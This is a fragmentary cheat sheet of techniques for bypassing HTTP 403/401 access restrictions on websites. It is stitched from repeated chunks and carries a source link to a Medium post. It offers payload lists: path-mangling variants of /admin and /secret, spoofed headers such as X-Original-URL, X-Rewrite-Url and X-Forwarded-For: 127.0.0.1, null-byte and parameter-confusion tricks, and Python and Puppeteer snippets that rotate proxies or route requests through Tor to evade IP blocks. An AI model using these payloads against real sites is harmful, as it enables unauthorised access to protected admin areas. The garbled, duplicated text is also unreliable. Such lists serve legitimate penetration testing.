# 403 Bypass — Tips

5 tips, payloads and methodology notes.

## 403

… get.com/admin..;/ -- Try to uppercase the alphabet in the url http://target.com/aDmIN -- Via Web Cache Poisoning GET /anything HTTP/1.1 Host: victim.com X­-Original-­URL: /admin -- User-Agent Spoofing import requests url = "http://target.com" headers = { "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.3"} response = requests.get(url, headers=headers) print(response.status_code) -- IP Rotation Rotating your IP address can help bypass some rate-limiting or geo-blocking measures. You can use proxies or VPNs for this purpose. proxies = { 'http': 'http://your_proxy_ip:port', 'https': 'http://your_proxy_ip:port' } response = requests.get(url, proxies=proxies) print(response.status_code) -- Referer Header Sometimes, adding a Referer header can make it appear as if the request is coming from a legitimate source. headers = { "Referer": "http://target.com", "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.3" } response = requests.get(url, headers=headers) print(response.status_code) -- Cookies Sometimes, websites use cookies to …

---

## Extract content

… content = driver.page_source print(content) driver.quit() Puppeteer Example: const puppeteer = require('puppeteer'); (async () => { const browser = await puppeteer.launch(); const page = await browser.newPage(); await page.goto('http://target.com'); // Perform actions like clicking buttons or filling forms await page.click('button#login');

---

## Extract content

… await puppeteer.launch(); const page = await browser.newPage(); await page.goto('http://target.com'); // Perform actions like clicking buttons or filling forms await page.click('button#login'); // Extract content const content = await page.content(); console.log(content); await browser.close(); })(); -- Using Tor or Other Anonymity Networks Using Tor or other anonymity networks can help bypass IP-based restrictions. import requests proxies = { 'http': 'socks5h://127.0.0.1:9050', 'https': 'socks5h://127.0.0.1:9050' } url = 'http://target.com' try: response = requests.get(url, proxies=proxies, timeout=10) print("Status Code:", response.status_code) print("Response Content:", response.text) except requests.exceptions.RequestException as e: print(f"Error: {e}") -- Checking for Bypass URLs Sometimes, websites have alternative URLs that are not protected by the same firewall rules. -- Fuzzing and Brute Forcing Tools like ffuf can be used to brute-force and discover hidden endpoints or parameters that might bypass restrictions. -- uri=°/https://evil.com -- /admin >> /admin/./ or /admin%2e/ -- switch http methods -- /admin >> /Admin or /aDmin -- parameter tampering >> ?fake_param=1 or …

---

## Extract content

… or /aDmin -- parameter tampering >> ?fake_param=1 or redirect=allowed -- parameter confusion >> ?admin=false&admin=true -- nullbyte injection: curl --path-as-is "https://example.com/admin.php%00.html" X-Custom-IP-Authorization: 127.0.0.1 X-Forwarded: 127.0.0.1 X-Forwarded-For: 127.0.0.1 X-Forwarded-Host: localhost X-Forwarded-By: 127.0.0.1 X-Forwarded-Port: 80 X-Forward-For: 127.0.0.1 X-Remote-IP: 127.0.0.1 X-Originating-IP: 127.0.0.1 X-Remote-Addr: 127.0.0.1 X-Client-IP: 127.0.0.1 X-Real-IP: 127.0.0.1 X-True-IP: 127.0.0.1 Redirect: http://localhost Referer: http://localhost Host: localhost X-Remote-IP: 10.10.10.10 target.com/secret target.com/%2e/secret /secret%20 /secret%09 /secret%00 /%90/secret /%2e/secret /secret/ /secret/. //secret// /./secret /;/secret /.;secret //;//secret /secret..;/ /secret/..;/ /secret.json /secret.css /secret.html /secret? /secret?? /secret??? /secret?testparam /secret# /secret#test • /res-api/<ID>/status → 200 OK • /res-api/<ID>/qwertyasdf → 404 • /res-api/<ID>/ → 403 Forbidden • /res-api/<ID>/?anyparam → 200 OK

---

## Front-server 401 bypass with X-Rewrite-Url / X-Original-Url processed by the back server

When a front nginx returns 401/403 for protected paths (e.g. /application-tokens with admin functions - users, projects, logs, access tokens), resend the request with X-Rewrite-Url: /<path> or X-Original-Url: /<path> - if the BACK server honors these path-override headers while the front server's ACL only matches the literal request path, the restriction is bypassed and the forbidden directory is served unauthenticated.

> Source: https://medium.com/@h3xm3st3r/unhiding-the-hidden-401-bypass-8a2f9e80c94d
